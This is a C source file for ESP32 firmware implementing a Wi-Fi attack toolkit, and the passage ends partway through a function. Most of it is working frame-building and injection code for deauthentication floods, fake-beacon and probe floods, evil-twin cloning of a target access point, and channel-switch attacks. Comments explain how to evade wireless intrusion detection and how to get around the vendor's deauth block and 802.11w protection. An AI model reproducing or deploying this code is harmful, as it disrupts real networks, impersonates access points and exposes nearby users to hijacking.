/**
 * @file div_atk.c
 * @brief Wi-Fi offensive toolkit ported from ESP32-DIV (MIT) to ESP-IDF.
 *
 * Authorized testing on your own hardware / networks only.
 */
#include "div_atk.h"

#include <stdlib.h>
#include <string.h>

#include "esp_event.h"
#include "esp_heap_caps.h"
#include "esp_log.h"
#include "esp_netif.h"
#include "esp_random.h"
#include "esp_timer.h"
#include "esp_wifi.h"
#include "freertos/FreeRTOS.h"
#include "freertos/task.h"

static const char *TAG = "div_atk";

#define ATK_MAX_SSID DIV_ATK_MAX_SSID
#define CH_MIN 1
#define CH_MAX 13
#define TICK_MIN_MS 1

typedef enum {
    MODE_IDLE = 0,
    MODE_DEAUTH,
    MODE_BEACON,
    MODE_PROBE,
    MODE_CLONE,
    MODE_CSA,
} atk_mode_t;

static struct {
    atk_mode_t   mode;
    TaskHandle_t task;
    volatile bool run;
    bool         inited;

    uint8_t bssid[6];
    uint8_t client[6];
    bool    bcast;
    uint8_t own_mac[6];

    /* 克隆轰炸：目标 AP 的身份 */
    uint8_t clone_bssid[6];
    char    clone_ssid[33];

    /* CSA 信道切换攻击：目标 AP 身份 + 要跳去的信道 */
    uint8_t csa_ch;
    bool    csa_privacy;
    uint8_t csa_count;      /* Channel Switch Count，3→2→1→0 循环 */
    char    csa_ssid[33];

    char     (*ssid)[33];   /* ATK_MAX_SSID × 33，PSRAM 分配，不占内部 DRAM */
    int      ssid_n;
    uint16_t pps;

    uint8_t  fixed_ch;   /* 0 = hop 1..13 */
    uint8_t  cur_ch;
    uint32_t tx_ok;
    uint32_t tx_fail;
    volatile uint32_t deauth_seen;
} S;

/* ───────────────────────── frame builders ───────────────────────── */

static int build_deauth(uint8_t *b, const uint8_t *bssid, const uint8_t *client)
{
    uint8_t *p = b;
    *p++ = 0xc0; *p++ = 0x00;             /* management / deauth */
    *p++ = 0x00; *p++ = 0x00;             /* duration */

    if (client) memcpy(p, client, 6);
    else        memset(p, 0xff, 6);
    p += 6;                                /* DA */

    memcpy(p, bssid, 6); p += 6;           /* SA = AP */
    memcpy(p, bssid, 6); p += 6;           /* BSSID */
    *p++ = 0x00; *p++ = 0x00;              /* sequence */

    *p++ = 0x07; *p++ = 0x00;              /* reason 7 */
    return (int)(p - b);
}

static int build_beacon(uint8_t *b, const char *ssid, const uint8_t *mac, uint8_t ch)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x80; *p++ = 0x00;              /* management / beacon */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, mac, 6);  p += 6;            /* SA */
    memcpy(p, mac, 6);  p += 6;            /* BSSID */
    *p++ = 0x00; *p++ = 0x00;              /* sequence */

    memset(p, 0x00, 8); p += 8;            /* timestamp */
    *p++ = 0x64; *p++ = 0x00;              /* beacon interval 100 TU */
    /* capability: ESS(0x01) | ShortSlot(0x20) = 0x21，开放网络。
     * 这里原来写的是 0x31，多置了 Privacy(0x10) 位 —— 帧里却没有 RSN/WPA IE，
     * 是个自相矛盾的畸形组合：手机照样列出，但会显示成"加密网络"（锁图标），
     * 而且连上去必然失败。0x21 与 build_probe_resp 保持一致，是真正的开放 AP。 */
    *p++ = 0x21; *p++ = 0x04;              /* capability: ESS | short slot, open */

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch ? ch : 6;   /* DS parameter */
    return (int)(p - b);
}

/* ── CSA：信道切换通告（Action 帧） ──
 *
 * IDF 5.5 封了 deauth(0x0c0)，但 action(0x0d0) 在白名单里。
 * Action 帧 category 0（频谱管理）action 4 = 信道切换通告：
 * 冒充目标 AP 广播"立刻切到信道 X"，客户端收到后会跟着跳走，
 * 效果等同于把客户端从原信道上赶下来，但完全不碰被禁的帧类型。
 *
 * 帧结构：
 *   [D0 00] DA=ff..[SA=BSSID][BSSID][seq]
 *   00            category = spectrum management
 *   04            action   = channel switch announcement
 *   01            mode     = 1 (停止发送后再切)
 *   new_ch
 *   count         = 1 (立即切换)
 *   25 03 01 new_ch count    ← Channel Switch Announcement IE (id 37)
 */
static int build_csa(uint8_t *b, const uint8_t *bssid, uint8_t new_ch, uint8_t count)
{
    uint8_t *p = b;
    *p++ = 0xd0; *p++ = 0x00;              /* management / action */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, bssid, 6);  p += 6;          /* SA = AP */
    memcpy(p, bssid, 6);  p += 6;          /* BSSID */
    *p++ = 0x00; *p++ = 0x00;              /* sequence */

    *p++ = 0x00;                           /* category: spectrum mgmt */
    *p++ = 0x04;                           /* action: CSA */
    *p++ = 0x01;                           /* switch mode: stop TX first */
    *p++ = new_ch;
    *p++ = count;

    *p++ = 0x25; *p++ = 0x03;              /* CSA IE */
    *p++ = 0x01; *p++ = new_ch; *p++ = count;
    return (int)(p - b);
}

/* 克隆信标 + CSA 元素：冒充目标 AP 自己在信标里宣告"要切信道了"。
 * 这比单发 Action 帧更接近真实 AP 的行为，客户端信任度更高。 */
static int build_beacon_csa(uint8_t *b, const char *ssid, const uint8_t *mac,
                            uint8_t cur_ch, uint8_t new_ch, uint8_t count,
                            bool privacy)
{
    uint8_t *p = b;
    size_t slen = strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x80; *p++ = 0x00;              /* management / beacon */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, mac, 6);  p += 6;            /* SA */
    memcpy(p, mac, 6);  p += 6;            /* BSSID */
    *p++ = 0x00; *p++ = 0x00;

    memset(p, 0x00, 8); p += 8;            /* timestamp */
    *p++ = 0x64; *p++ = 0x00;              /* beacon interval 100 TU */
    /* capability：ESS(0x01) + ShortSlot(0x20)，加密网络再加 Privacy(0x10)。
     * 这里必须跟目标 AP 对上 —— 开放网络却声明加密，客户端会认为这条信标可疑。 */
    *p++ = privacy ? 0x31 : 0x21;
    *p++ = 0x04;

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE */
    memcpy(p, ssid, slen); p += slen;

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = cur_ch ? cur_ch : 6;   /* DS: 当前信道 */

    /* Channel Switch Announcement IE (id 37 = 0x25)
     * count 单位是 TBTT（信标周期数）：3→2→1→0 递减才是真实 AP 的节奏。
     * 恒为 1 那种写法太假，部分客户端会因为不连续而忽略。 */
    *p++ = 0x25; *p++ = 0x03;
    *p++ = 0x01;                           /* mode: 停止发送后再切 */
    *p++ = new_ch;
    *p++ = count;
    return (int)(p - b);
}

/* 生成一个"本地管理"地址的随机 MAC。
 * 真手机的 MAC 随机化就是把这个位置起来：bit1=1(本地管理)、bit0=0(单播)。
 * 有了这个，64 条探测看起来才是 64 台不同设备，
 * 而不是一台设备连扫 64 个名字 —— 后者恰恰是扫描器的典型特征。 */
static void rand_client_mac(uint8_t *m)
{
    esp_fill_random(m, 6);
    m[0] = (uint8_t)((m[0] & 0xFC) | 0x02);
}

/* 探测帧尾部的扩展 IE：extended supported rates + HT capabilities。
 * 真手机的探测请求都会带这两项，只有 SSID/rates/DS 三个 IE 太干净了，
 * 上游 AP 或 WIDS 一眼能看出是造的。 */
static uint8_t *probe_put_ies(uint8_t *p)
{
    /* extended supported rates (id 50) */
    *p++ = 0x32; *p++ = 0x04;
    *p++ = 0x0c; *p++ = 0x12; *p++ = 0x18; *p++ = 0x24;

    /* HT capabilities (id 45)，固定 26 字节 */
    *p++ = 0x2d; *p++ = 0x1a;
    *p++ = 0xef; *p++ = 0x09;      /* HT cap info: LDPC / 40MHz / SGI */
    *p++ = 0x1b;                   /* A-MPDU parameters */
    memset(p, 0x00, 16); p += 16;  /* supported MCS set */
    *(p - 16) = 0xff;              /* RX MCS 0-7 */
    *p++ = 0x00; *p++ = 0x00;      /* HT extended capabilities */
    memset(p, 0x00, 4); p += 4;    /* TX beamforming capabilities */
    *p++ = 0x00;                   /* ASEL */
    return p;
}

static int build_probe(uint8_t *b, const char *ssid, const uint8_t *src,
                       uint8_t ch, bool broadcast)
{
    uint8_t *p = b;
    size_t slen = broadcast ? 0 : strlen(ssid);
    if (slen > 32) slen = 32;

    *p++ = 0x40; *p++ = 0x00;              /* management / probe request */
    *p++ = 0x00; *p++ = 0x00;
    memset(p, 0xff, 6); p += 6;            /* DA broadcast */
    memcpy(p, src, 6);  p += 6;            /* SA = 伪装的客户端 MAC */
    memset(p, 0xff, 6); p += 6;            /* BSSID wildcard */

    /* 随机序列号。恒为 0 的 seq 是最明显的伪造特征之一。
     * Sequence Control 是 16 位：高 12 位 = 序号，低 4 位 = 分片号。
     * 分片号必须是 0，所以随机出来的序号要左移 4 位再写。 */
    uint16_t sc = (uint16_t)((esp_random() & 0x0fff) << 4);
    *p++ = (uint8_t)(sc & 0xff);
    *p++ = (uint8_t)(sc >> 8);

    *p++ = 0x00; *p++ = (uint8_t)slen;     /* SSID IE，广播探测长度为 0 */
    if (slen) { memcpy(p, ssid, slen); p += slen; }

    *p++ = 0x01; *p++ = 0x08;              /* supported rates */
    *p++ = 0x82; *p++ = 0x84; *p++ = 0x8b; *p++ = 0x96;
    *p++ = 0x24; *p++ = 0x30; *p++ = 0x48; *p++ = 0x6c;

    *p++ = 0x03; *p++ = 0x01; *p++ = ch ? ch : 6;   /* DS parameter */

    p = probe_put_ies(p);
    return (int)(p - b);
}

static void inject_if(wifi_interface_t ifx, uint8_t *f, int len)
{
    /* 驱动 TX 队列满时会立刻返回错误。给一次重试的机会：每个 tick 排空一帧，
     * 等 1ms 再试通常就过了。真正不被白名单放行的帧（如 deauth）重试也没用，
     * 但代价只是一次空调用。 */
    esp_err_t e = ESP_ERR_INVALID_STATE;
    for (int attempt = 0; attempt < 2; attempt++) {
        e = esp_wifi_80211_tx(ifx, f, len, false);
        if (e == ESP_OK) {
            S.tx_ok++;
            return;
        }
        if (attempt == 0) vTaskDelay(1);
    }

    /* 失败时把真实错误码打出来。之前只统计 ok/fail 数量，看不出是
     * 帧类型被拒(unsupport)还是接口不对(ESP_ERR_WIFI_IF)还是参数问题。 */
    if (S.tx_fail < 3 || (S.tx_fail % 300) == 0) {
        uint32_t fc = (uint32_t)f[0] | ((uint32_t)f[1] << 8);
        ESP_LOGW(TAG, "tx fail fc=0x%03x if=%d err=%s (%s)",
                 (unsigned)fc, (int)ifx, esp_err_to_name(e),
                 (S.mode == MODE_DEAUTH) ? "deauth" :
                 (S.mode == MODE_BEACON) ? "beacon" : "probe");
    }
    S.tx_fail++;
}

/* 兼容旧调用：默认走 AP 接口 */
static inline void inject(uint8_t *f, int len)
{
    inject_if(WIFI_IF_AP, f, len);
}

/* ───────────────────────── attack task ───────────────────────── */

/* 实测发射速率：给 UI 看"到底发出去了多少"，调 pps 时靠它判断有没有撞墙。
 * 只在 atk_task 里累加 tx_ok，这里按 0.5 秒窗口做差。 */
static uint32_t s_pps_last_ok;
static uint32_t s_pps_last_us;
static uint32_t s_pps_now;

uint32_t div_atk_pps_now(void)
{
    uint32_t now = (uint32_t)esp_timer_get_time();
    uint32_t dt = now - s_pps_last_us;
    if (dt < 500000) return s_pps_now;

    uint32_t ok = S.tx_ok;
    uint64_t d = (uint64_t)(ok - s_pps_last_ok) * 1000000ULL;
    s_pps_now = (uint32_t)(d / dt);
    s_pps_last_ok = ok;
    s_pps_last_us = now;
    return s_pps_now;
}

void div_atk_get_cfg(uint16_t *pps, int *ssid_n, uint8_t *fixed_ch)
{
    if (pps) *pps = S.pps;
    if (ssid_n) *ssid_n = S.ssid_n;
    if (fixed_ch) *fixed_ch = S.fixed_ch;
}

/* 相邻两帧之间的间隔（微秒）。
 *
 * 这里必须是"每帧"的间隔，不能按"一轮扫完再睡"来算。
 * 之前是把 N 个诱饵一口气全塞给驱动、然后才 sleep，驱动 TX 队列瞬间打满，
 * 绝大多数 esp_wifi_80211_tx() 直接返回失败（实测 fail 是 ok 的 5 倍，
 * live 只有 set 的 1/6）。按帧均匀铺开，队列才来得及排空。 */
static uint32_t frame_period_us(void)
{
    uint16_t pps = S.pps ? S.pps : 50;
    /* 空口上限大约 850 fps（83 字节帧 @1Mbps + DIFS/退避） */
    if (pps > 1000) pps = 1000;
    return (uint32_t)(1000000u / pps);
}

/* 精确等到 deadline_us。
 *
 * 原来写的是"发完一轮再 vTaskDelay(tick_ms)"，于是
 *     真实周期 = 发送耗时 + tick_ms
 * 发送本身的开销被叠加成了额外延迟 —— 这就是 live 一直明显低于 set 的根因
 * （N=64/pps=400 时 tick_ms=160ms，发 64 帧要 ~75ms，实测只有 ~270 fps）。
 * 改成对着绝对截止时刻等，发送耗时自然被吸收进周期里。 */
static void pace_until(uint32_t deadline_us)
{
    for (;;) {
        if (!S.run) return;
        int32_t left = (int32_t)(deadline_us - (uint32_t)esp_timer_get_time());
        if (left <= 1000) break;

        uint32_t sleep_ms = (uint32_t)(left - 1000) / 1000u;
        if (sleep_ms == 0) break;
        vTaskDelay(pdMS_TO_TICKS(sleep_ms));
    }

    /* 最后不到 1ms（CONFIG_FREERTOS_HZ=1000）忙等，精度到微秒 */
    while (S.run) {
        if ((int32_t)(deadline_us - (uint32_t)esp_timer_get_time()) <= 0) return;
    }
}

static void atk_task(void *arg)
{
    uint8_t frame[160];
    int idx = 0;
    TickType_t last_hop = xTaskGetTickCount();
    uint32_t next_us = (uint32_t)esp_timer_get_time();

    while (S.run) {
        if (S.fixed_ch == 0) {
            TickType_t now = xTaskGetTickCount();
            /* 洪泛时每个信道多停一会儿：一轮扫不完整就跳走，
             * 扫描端很可能一个诱饵都抓不到，看起来就是"没效果"。 */
            uint32_t hop_ms = (S.mode == MODE_BEACON || S.mode == MODE_PROBE) ? 400u : 100u;
            if ((now - last_hop) >= pdMS_TO_TICKS(hop_ms)) {
                last_hop = now;
                S.cur_ch = (S.cur_ch >= CH_MAX) ? CH_MIN : (uint8_t)(S.cur_ch + 1);
                esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
            }
        } else {
            /* 锁定信道时必须真的切过去。start_mode 里的 stop_all() 会把射频
             * 复位到信道 6，如果这里只更新变量，deauth 就会全发在错误信道上，
             * 计数一直涨但对端毫无反应。 */
            if (S.cur_ch != S.fixed_ch) {
                S.cur_ch = S.fixed_ch;
                esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
            }
        }

        switch (S.mode) {
        case MODE_DEAUTH: {
            int n = build_deauth(frame, S.bssid, S.bcast ? NULL : S.client);
            inject(frame, n);
            break;
        }
        case MODE_BEACON: {
            /* 每轮只发一帧，靠 idx 轮转覆盖所有诱饵。
             * 这样 pps 就是真实的"每秒帧数"，每个诱饵的刷新率 = pps / ssid_n，
             * 而且驱动队列不会被一口气打满。 */
            int k = (S.ssid_n > 0) ? (idx % S.ssid_n) : 0;
            uint8_t mac[6];
            memcpy(mac, S.own_mac, 6);
            /* 每个诱饵用不同 BSSID（只改末字节，保留厂商 OUI），
             * 否则 64 个假 AP 共用一个 BSSID，一眼就假。 */
            mac[5] = (uint8_t)(S.own_mac[5] + k * 7);
            int n = build_beacon(frame, S.ssid[k], mac, S.cur_ch);
            inject(frame, n);
            idx++;
            break;
        }
        case MODE_PROBE: {
            /* 每帧换一个随机客户端 MAC：洪泛才像"很多台设备各自在找网络" */
            uint8_t mac[6];
            rand_client_mac(mac);

            /* 每 4 帧插一帧广播探测（SSID 长度 0）。那是手机解锁瞬间真正发的帧，
             * 周围所有 AP 都会应答，触发面比定向探测大得多。 */
            bool bcast = ((idx % 4) == 0);
            int k = (S.ssid_n > 0) ? (idx % S.ssid_n) : 0;
            int n = build_probe(frame, S.ssid[k], mac, S.cur_ch, bcast);
            /* 探测请求是"客户端身份"的帧，用 STA 接口发才符合驱动预期 */
            inject_if(WIFI_IF_STA, frame, n);
            idx++;
            break;
        }
        case MODE_CLONE: {
            /* 用目标 AP 的 BSSID + SSID 广播信标：制造一个同身份的假 AP。
             * beacon(0x080) 在 IDF 5.5 的白名单内，实测可发。 */
            int n = build_beacon(frame, S.clone_ssid, S.clone_bssid, S.cur_ch);
            inject_if(WIFI_IF_AP, frame, n);
            break;
        }
        case MODE_CSA: {
            /* 信标为主：广播 Action 帧多数客户端会直接丢弃（规范要求单播给
             * 每个已关联客户端），所以按 1 帧 Action 配 4 帧信标发，
             * 把空口集中在真正有效的路径上。
             *
             * 信标永远不会被加密，即使客户端开了 PMF(802.11w) 也会处理里面的
             * CSA IE —— 这是 deauth 被封之后唯一还走得通的踢线方式。
             *
             * count 按 3→2→1→0 循环，跟真实 AP 宣告的节奏一致。 */
            uint8_t cnt = S.csa_count;

            if ((idx % 5) == 0) {
                int n = build_csa(frame, S.bssid, S.csa_ch, cnt);
                inject_if(WIFI_IF_AP, frame, n);
            } else {
                int n = build_beacon_csa(frame, S.csa_ssid, S.bssid, S.cur_ch,
                                         S.csa_ch, cnt, S.csa_privacy);
                inject_if(WIFI_IF_AP, frame, n);
            }
            idx++;

            S.csa_count = (cnt == 0) ? 3 : (uint8_t)(cnt - 1);
            break;
        }
        default:
            break;
        }

        /* 按绝对截止时刻节拍：发送耗时会被吸收进周期，不再额外叠加延迟。
         * 追不上（真撞空口墙）就重新对齐，live 会自然停在硬件上限。 */
        next_us += frame_period_us();
        if ((int32_t)(next_us - (uint32_t)esp_timer_get_time()) > 0) {
            pace_until(next_us);
        } else {
            next_us = (uint32_t)esp_timer_get_time();
        }
    }

    S.mode = MODE_IDLE;
    S.task = NULL;
    vTaskDelete(NULL);
}

static bool start_mode(atk_mode_t mode)
{
    if (!S.inited && !div_atk_init()) return false;
    div_atk_stop_all();

    /* stop_all() 把射频放回信道 6；锁定信道时要在这里立刻切回去，
     * 否则第一轮注入会发在错误信道上。 */
    if (S.fixed_ch != 0) {
        S.cur_ch = S.fixed_ch;
        esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
    }

    S.tx_ok = 0;
    S.tx_fail = 0;
    /* 速率计量跟着归零，否则第一秒会算上一次的残留 */
    s_pps_last_ok = 0;
    s_pps_last_us = (uint32_t)esp_timer_get_time();
    s_pps_now = 0;
    S.run = true;
    S.mode = mode;

    /* 钉到核心 1 并把优先级提到 8：让注入和 WiFi/LVGL（核心 0）互不抢占 */
    if (xTaskCreatePinnedToCore(atk_task, "div_atk", 4096, NULL, 8, &S.task, 1) != pdPASS) {
        S.run = false;
        S.mode = MODE_IDLE;
        ESP_LOGE(TAG, "task create failed");
        return false;
    }
    ESP_LOGW(TAG, "attack mode %d started (pps=%u, ch=%u)", (int)mode, (unsigned)S.pps,
             (unsigned)S.fixed_ch);
    return true;
}

/* ───────────────────────── public API ───────────────────────── */

bool div_atk_init(void)
{
    if (S.inited) return true;

    /* 128 个诱饵 SSID 共 4.2 KB，优先放 PSRAM，别啃内部 DRAM */
    if (S.ssid == NULL) {
        S.ssid = heap_caps_malloc(sizeof(*S.ssid) * ATK_MAX_SSID, MALLOC_CAP_SPIRAM);
        if (S.ssid == NULL) {
            S.ssid = malloc(sizeof(*S.ssid) * ATK_MAX_SSID);
        }
        if (S.ssid == NULL) {
            ESP_LOGE(TAG, "ssid pool alloc failed (%u B)",
                     (unsigned)(sizeof(*S.ssid) * ATK_MAX_SSID));
            return false;
        }
        memset(S.ssid, 0, sizeof(*S.ssid) * ATK_MAX_SSID);
    }

    esp_netif_init();                 /* ok if already initialised */
    esp_event_loop_create_default();  /* ok if already created */

    /* esp_netif_create_default_wifi_ap() 每次调用都会新建一个 netif。
     * 模式切换时会反复 init/deinit，不挡住就会一路泄漏内部 RAM。 */
    static bool s_ap_netif;
    if (!s_ap_netif) {
        if (esp_netif_create_default_wifi_ap() != NULL) {
            s_ap_netif = true;
        }
    }

    wifi_mode_t mode;
    if (esp_wifi_get_mode(&mode) != ESP_OK) {
        wifi_init_config_t cfg = WIFI_INIT_CONFIG_DEFAULT();
        esp_err_t err = esp_wifi_init(&cfg);
        if (err != ESP_OK && err != ESP_ERR_WIFI_INIT_STATE) {
            ESP_LOGE(TAG, "esp_wifi_init: %s", esp_err_to_name(err));
            return false;
        }
        esp_wifi_set_storage(WIFI_STORAGE_RAM);
        esp_wifi_set_mode(WIFI_MODE_APSTA);

        wifi_config_t ap = {0};
        memcpy(ap.ap.ssid, "DIV", 3);
        ap.ap.ssid_len = 3;
        ap.ap.channel = 6;
        ap.ap.max_connection = 4;
        ap.ap.authmode = WIFI_AUTH_OPEN;
        esp_wifi_set_config(WIFI_IF_AP, &ap);
        esp_wifi_start();
    } else {
        /* Radio already up (ESP-NOW): just add the AP interface. */
        if (esp_wifi_set_mode(WIFI_MODE_APSTA) != ESP_OK) {
            ESP_LOGW(TAG, "could not switch to APSTA (ESP-NOW may own the mode)");
        }
    }

    if (esp_wifi_get_mac(WIFI_IF_AP, S.own_mac) != ESP_OK) {
        if (esp_wifi_get_mac(WIFI_IF_STA, S.own_mac) != ESP_OK) {
            memset(S.own_mac, 0x02, 6);
        }
    }

    S.cur_ch = 6;
    S.fixed_ch = 0;
    S.pps = 50;
    S.inited = true;
    esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
    ESP_LOGI(TAG, "ready (ap mac %02x:%02x:%02x:%02x:%02x:%02x)", S.own_mac[0], S.own_mac[1],
             S.own_mac[2], S.own_mac[3], S.own_mac[4], S.own_mac[5]);
    return true;
}

void div_atk_deinit(void)
{
    div_atk_stop_all();
    S.inited = false;
}

void div_atk_stop_all(void)
{
    S.run = false;
    for (int i = 0; i < 50 && S.task; i++) {
        vTaskDelay(pdMS_TO_TICKS(10));
    }
    S.mode = MODE_IDLE;
    S.cur_ch = 6;
    /* 注意：这里**不能**关 promiscuous。
     *
     * 混杂模式不是 div_atk 拥有的。KARMA / MANA / HIDDEN 都需要
     * "一边混杂收帧、一边原始注入"同时进行，而它们起发射任务时会走到这里：
     *   karma_publish() → div_atk_beacon_start() → start_mode() → stop_all()
     * 一旦在这里关掉混杂模式，KARMA 发布完第一批假 AP 就再也收不到探测请求，
     * HIDDEN 更是从启动那一刻起就是聋的（promiscuous_set(true) 之后
     * 立刻被 div_atk_clone_start() 关掉）。
     * 开关混杂模式由 div_wifi 自己的 stop 函数负责。 */
    esp_wifi_set_channel(6, WIFI_SECOND_CHAN_NONE);
}

bool div_atk_running(void) { return S.run; }

void div_atk_set_channel(uint8_t channel)
{
    S.fixed_ch = (channel >= CH_MIN && channel <= CH_MAX) ? channel : 0;
}

void div_atk_stats(uint32_t *tx_ok, uint32_t *tx_fail, uint8_t *channel)
{
    if (tx_ok)     *tx_ok = S.tx_ok;
    if (tx_fail)   *tx_fail = S.tx_fail;
    if (channel)   *channel = S.run ? S.cur_ch : 0;
}

uint32_t div_atk_deauth_seen(void) { return S.deauth_seen; }

/* ───────────────────────── scanning ───────────────────────── */

int div_atk_scan_aps(div_ap_t *out, int max)
{
    if (!out || max <= 0) return 0;
    if (!S.inited && !div_atk_init()) return 0;
    div_atk_stop_all();

    wifi_scan_config_t cfg = {0};
    cfg.show_hidden = true;
    if (esp_wifi_scan_start(&cfg, true) != ESP_OK) {
        ESP_LOGW(TAG, "scan failed");
        return 0;
    }

    uint16_t num = 0;
    esp_wifi_scan_get_ap_num(&num);
    if (num == 0) return 0;
    if (num > DIV_ATK_MAX_AP) num = DIV_ATK_MAX_AP;

    wifi_ap_record_t *recs = calloc(num, sizeof(wifi_ap_record_t));
    if (!recs) return 0;
    if (esp_wifi_scan_get_ap_records(&num, recs) != ESP_OK) {
        free(recs);
        return 0;
    }

    int n = 0;
    for (int i = 0; i < num && n < max; i++) {
        memcpy(out[n].bssid, recs[i].bssid, 6);
        memset(out[n].ssid, 0, sizeof(out[n].ssid));
        memcpy(out[n].ssid, recs[i].ssid, sizeof(recs[i].ssid));
        out[n].channel = recs[i].primary;
        out[n].rssi = recs[i].rssi;
        out[n].auth = recs[i].authmode;
        n++;
    }
    free(recs);
    return n;
}

/* ── passive client discovery ── */

static struct {
    const uint8_t *bssid;
    div_sta_t     *out;
    int            max;
    int            n;
} F;

static void sniff_cb(void *buf, wifi_promiscuous_pkt_type_t type)
{
    const wifi_promiscuous_pkt_t *pkt = (const wifi_promiscuous_pkt_t *)buf;
    const uint8_t *f = pkt->payload;
    int len = pkt->rx_ctrl.sig_len;
    if (len < 24) return;

    uint8_t fc0 = f[0];
    if (fc0 == 0xc0 || fc0 == 0xa0) S.deauth_seen++;   /* deauth / disassoc */

    if ((fc0 & 0x0c) == 0x04) return;                  /* control frame: no addr3 */
    if (!F.bssid) return;

    const uint8_t *a1 = f + 4;
    const uint8_t *a2 = f + 10;

    /* 判断客户端要按 addr1/addr2，**不能按 addr3**。
     *
     * 802.11 里这三个地址的含义随方向变：
     *   客户端 → AP（ToDS）  : a1 = AP      a2 = 客户端  a3 = 目的地址
     *   AP → 客户端（FromDS）: a1 = 客户端  a2 = AP      a3 = 源地址
     *
     * addr3 是"远端地址"（网关或另一台内网设备），并不是 AP 的 MAC。
     * 原来要求 a3 == BSSID，只有关联帧和极少数内部帧能过，
     * 绝大部分真实数据流量被直接丢掉，找到的客户端数量严重偏低。 */
    const uint8_t *cand;
    if (memcmp(a1, F.bssid, 6) == 0) {
        cand = a2;                                     /* ToDS：对端是客户端 */
    } else if (memcmp(a2, F.bssid, 6) == 0) {
        cand = a1;                                     /* FromDS：对端是客户端 */
    } else {
        return;                                        /* 和这个 AP 无关 */
    }

    if (memcmp(cand, F.bssid, 6) == 0) return;
    if (cand[0] & 0x01) return;                        /* multicast / broadcast */

    for (int i = 0; i < F.n; i++) {
        if (memcmp(F.out[i].mac, cand, 6) == 0) {
            F.out[i].rssi = pkt->rx_ctrl.rssi;
            return;
        }
    }
    if (F.n >= F.max) return;

    memcpy(F.out[F.n].mac, cand, 6);
    memcpy(F.out[F.n].bssid, F.bssid, 6);
    F.out[F.n].rssi = pkt->rx_ctrl.rssi;
    F.n++;
}

int div_atk_find_clients(const uint8_t bssid[6], div_sta_t *out, int max, uint32_t listen_ms)
{
    if (!bssid || !out || max <= 0) return 0;
    if (!S.inited && !div_atk_init()) return 0;
    div_atk_stop_all();

    F.bssid = bssid;
    F.out = out;
    F.max = max;
    F.n = 0;

    wifi_promiscuous_filter_t filt = {
        .filter_mask = WIFI_PROMIS_FILTER_MASK_MGMT | WIFI_PROMIS_FILTER_MASK_DATA,
    };
    esp_wifi_set_promiscuous_filter(&filt);
    esp_wifi_set_promiscuous_rx_cb(sniff_cb);
    esp_wifi_set_promiscuous(true);

    TickType_t t0 = xTaskGetTickCount();
    if (S.fixed_ch != 0) {
        /* 锁定了目标 AP：客户端只会出现在这个信道上。
         * 全信道轮询等于把 3 秒切成 13 份，每个信道只待 150ms，命中率极低。 */
        S.cur_ch = S.fixed_ch;
        esp_wifi_set_channel(S.cur_ch, WIFI_SECOND_CHAN_NONE);
        vTaskDelay(pdMS_TO_TICKS(listen_ms));
    } else {
        uint8_t ch = 1;
        while ((xTaskGetTickCount() - t0) < pdMS_TO_TICKS(listen_ms)) {
            esp_wifi_set_channel(ch, WIFI_SECOND_CHAN_NONE);
            S.cur_ch = ch;
            vTaskDelay(pdMS_TO_TICKS(150));
            ch = (ch >= CH_MAX) ? CH_MIN : (uint8_t)(ch + 1);
        }
    }

    esp_wifi_set_promiscuous(false);
    F.bssid = NULL;
    return F.n;
}

/* ───────────────────────── attacks ───────────────────────── */

bool div_atk_deauth_start(const uint8_t bssid[6], const uint8_t client[6], uint16_t pps)
{
    if (!bssid) return false;
    memcpy(S.bssid, bssid, 6);
    if (client) {
        memcpy(S.client, client, 6);
        S.bcast = false;
    } else {
        memset(S.client, 0xff, 6);
        S.bcast = true;
    }
    S.ssid_n = 1;
    memset(S.ssid[0], 0, sizeof(S.ssid[0]));
    S.pps = pps ? pps : 50;
    return start_mode(MODE_DEAUTH);
}

void div_atk_deauth_stop(void) { div_atk_stop_all(); }

bool div_atk_clone_start(const uint8_t bssid[6], const char *ssid, uint16_t pps)
{
    if (!bssid) return false;

    memcpy(S.clone_bssid, bssid, 6);
    memset(S.clone_ssid, 0, sizeof(S.clone_ssid));
    if (ssid != NULL) {
        size_t n = strlen(ssid);
        if (n > 32) n = 32;
        memcpy(S.clone_ssid, ssid, n);
    }

    S.ssid_n = 1;
    S.pps = pps ? pps : 50;
    /* 不动 fixed_ch：调用方已经用 div_atk_set_channel() 锁好目标信道了 */
    return start_mode(MODE_CLONE);
}

void div_atk_clone_stop(void) { div_atk_stop_all(); }

bool div_atk_csa_start(const uint8_t bssid[6], const char *ssid, uint8_t new_ch,
                       uint16_t pps, bool privacy)
{
    if (!bssid) return false;
    memcpy(S.bssid, bssid, 6);
    memset(S.csa_ssid, 0, sizeof(S.csa_ssid));
    if (ssid != NULL) {
        size_t n = strlen(ssid);
        if (n > 32) n = 32;
        memcpy(S.csa_ssid, ssid, n);
    }
    S.csa_ch = (new_ch >= CH_MIN && new_ch <= CH_MAX) ? new_ch : 1;
    S.csa_privacy = privacy;
    S.csa_count = 3;                 /* 从 3 开始递减，像真 AP 那样 */
    S.pps = pps ? pps : 50;
